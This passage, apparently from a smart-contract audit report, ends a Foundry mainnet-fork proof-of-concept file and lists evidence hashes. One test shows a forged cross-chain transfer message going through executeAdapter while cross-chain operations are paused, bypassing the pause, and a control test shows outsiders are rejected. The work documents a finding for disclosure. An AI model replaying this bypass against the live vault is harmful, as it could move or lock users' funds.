        emit log_named_uint("settlementAllowedAt after phantom delivery", vault.settlementAllowedAt());
    }

    /// @notice FINDING #197 on mainnet: after a real CORE_PAUSE_MANAGER sets
    ///         PauseMask.CROSS_CHAIN_OPERATIONS_PAUSED (1<<8), the CCIP-router entry point is
    ///         blocked (FlowPaused) but executeAdapter -> onCCIPReceive still accepts the very
    ///         same forged message and dispatches the outbound CCIP TransferApproval.
    function test_4_197_crossChainPaused_routerBlocked_executeAdapterBypass() external {
        ICoreFork core = ICoreFork(CORE);
        IVaultFork vault = IVaultFork(VAULT);

        _assertEq(core.globalPauseMask(), 0, "globalPauseMask initially 0");

        vm.prank(PAUSE_MANAGER);
        core.setGlobalPauseMask(PauseMask.CROSS_CHAIN_OPERATIONS_PAUSED);
        _assertEq(core.globalPauseMask(), PauseMask.CROSS_CHAIN_OPERATIONS_PAUSED, "pause bit 1<<8 set");

        CCIPClient.Any2EVMMessage memory forged = _forgedTransferRequest(1, 777e18);

        // (a) router-delivered path is paused: even the real CCIP router is rejected FlowPaused
        vm.prank(ROUTER);
        (bool ok, bytes memory ret) = address(vault).call(
            abi.encodeCall(IVaultFork.ccipReceive, (forged))
        );
        _assertEq(ok ? 1 : 0, 0, "router ccipReceive must revert while CROSS_CHAIN_OPERATIONS_PAUSED");
        bytes4 errSel;
        if (ret.length >= 4) {
            assembly {
                errSel := mload(add(ret, 0x20))
            }
        }
        _assertEq(
            uint32(errSel),
            uint32(IUFarmVaultErrors.FlowPaused.selector),
            "revert selector == FlowPaused()"
        );

        // (b) executeAdapter path still accepts the same forged message while paused
        vm.prank(HOLDER);
        vault.executeAdapter(
            CROSS_CHAIN_ADAPTER_ID,
            abi.encodeCall(ICrossChainAdapter.onCCIPReceive, (forged))
        );

        (uint8 state, bool outboxExists) = vault.crossChainState();
        _assertEq(state, 3, "state advanced to AwaitingSatelliteCompletion despite pause bit");
        _assertEq(outboxExists ? 1 : 0, 0, "outbound TransferApproval dispatched despite pause bit");
        _assertEq(vault.settlementAllowedAt(), type(uint256).max, "settlement locked despite pause bit");

        emit log_named_uint("globalPauseMask after", core.globalPauseMask());
        emit log_named_uint("state after executeAdapter while paused", state);
        emit log_named_uint("settlementAllowedAt after executeAdapter while paused", vault.settlementAllowedAt());
    }

    /// @notice Negative control: an unprivileged account cannot reach the gateway.
    function test_5_outsider_cannot_executeAdapter() external {
        IVaultFork vault = IVaultFork(VAULT);
        address outsider = address(0xBEEF);
        _assertEq(vault.permissionMask(outsider), 0, "outsider has zero vault permissions");

        bytes memory data = abi.encodeCall(ICrossChainAdapter.onCCIPReceive, (_forgedTransferRequest(1, 777e18)));
        vm.prank(outsider);
        (bool ok, bytes memory ret) = address(vault).call(
            abi.encodeCall(IVaultFork.executeAdapter, (CROSS_CHAIN_ADAPTER_ID, data))
        );
        _assertEq(ok ? 1 : 0, 0, "outsider executeAdapter must revert");
        bytes4 errSel;
        if (ret.length >= 4) {
            assembly {
                errSel := mload(add(ret, 0x20))
            }
        }
        _assertEq(
            uint32(errSel),
            uint32(IUFarmVaultErrors.Unauthorized.selector),
            "revert selector == Unauthorized(address)"
        );
    }

    // ---------------- helpers ----------------

    function _countTopic(Vm.Log[] memory logs, bytes32 topic0) internal pure returns (uint256 count) {
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].topics.length > 0 && logs[i].topics[0] == topic0) {
                count++;
            }
        }
    }
}
```

## Appendix B — work-dir evidence hashes

```
2843960ada999131785d317abcf58c941832a1f1b3019cb2d249fd762ebc3baf  proj/foundry/poc/I8200MainnetForkPoC.t.sol
d88fe2d75151c24824771344182d085e20aeda3ae929e3298c4848993ec2c23a  forge_test_output_final.txt
72fcb5ae68c9b69fe7a154b16cffd95862412cd3d696d909cfca6dfeb067da58  forge_trace_test2.txt
9f0aa86892ee7dc079c82fe3b485feadb5e0f7ad785cb009dea5efda2c7940df  forge_trace_test34.txt
161b6a2d83e740f6995c8e2ff81316065ea85d01254b6688bcb72418bb08660e  onchain_state.json
505f1c6a80a749c752b96521485cba68a119c1e8fbc8b31ac77f141c1a7dc23c  verify_bytecode_output.txt
```
